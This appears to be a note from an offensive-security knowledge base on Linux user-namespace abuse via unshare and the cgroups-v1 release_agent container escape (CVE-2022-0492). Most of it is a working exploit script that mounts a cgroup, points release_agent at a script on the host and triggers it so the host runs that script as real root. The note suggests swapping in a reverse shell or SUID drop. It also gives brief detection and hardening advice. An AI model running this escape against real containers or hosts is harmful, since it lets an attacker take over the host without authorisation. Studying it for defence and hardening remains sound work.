# Namespace and Unshare Escape

**Linux namespaces isolate containers; the same primitives an unprivileged user can create with `unshare` are also the building blocks of several container-to-host escapes.** When unprivileged user namespaces are permitted, a low-privileged user can become root *inside a new namespace* and then abuse a kernel or cgroup flaw to affect the host. This note covers the generic namespace primitives and the notable cgroups-v1 `release_agent` escape (CVE-2022-0492), which turns `CAP_SYS_ADMIN` inside a container (or a fresh user namespace) into host root.

## Check what is permitted

```bash
cat /proc/sys/kernel/unprivileged_userns_clone 2>/dev/null   # 1 = unprivileged user ns allowed
cat /proc/sys/user/max_user_namespaces 2>/dev/null
capsh --print | grep -i sys_admin                             # CAP_SYS_ADMIN present?
```

## Become root in a new user namespace

```bash
# unprivileged user -> uid 0 inside a new namespace (no host privilege yet)
unshare -Ur /bin/bash
id            # uid=0(root) *inside the namespace*
```

This alone is not host root — it is the setup for a kernel/cgroup bug that crosses the boundary.

## cgroups release_agent escape (CVE-2022-0492)

With `CAP_SYS_ADMIN` in a (user) namespace and a writable cgroup-v1 hierarchy, the `release_agent` — a host-side program run as **real root** when a cgroup empties — can be pointed at an attacker script:

```bash
# untested - inside a namespace/container with CAP_SYS_ADMIN
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp && mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
printf '#!/bin/sh\nps aux > %s/output\n' "$host_path" > /cmd && chmod +x /cmd
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"   # empties cgroup -> host runs /cmd as root
cat /output
```

Swap the payload for a reverse shell or a SUID drop to gain host root.

## Detection and defenses

- **Detection:** `unshare`/namespace creation by unprivileged users (auditd), cgroup `release_agent` writes, mounts inside containers.
- **Defenses:** disable unprivileged user namespaces (`kernel.unprivileged_userns_clone=0`); drop `CAP_SYS_ADMIN` from containers; use cgroups v2 (no `release_agent`); apply seccomp/AppArmor container profiles; patch.

## Related
- [Linux Privilege Escalation](README.md) — module MOC
- [Container and Docker Escape](Container-and-Docker-Escape.md) — full container-escape catalogue
- [LXD LXC Group Privilege Escalation](LXD-LXC-Group-Privilege-Escalation.md) — the group-based escape
- [OverlayFS Privilege Escalation](OverlayFS-Privilege-Escalation.md) — another user-namespace-enabled bug
- [Linux Capabilities](Linux-Capabilities.md) — CAP_SYS_ADMIN and friends
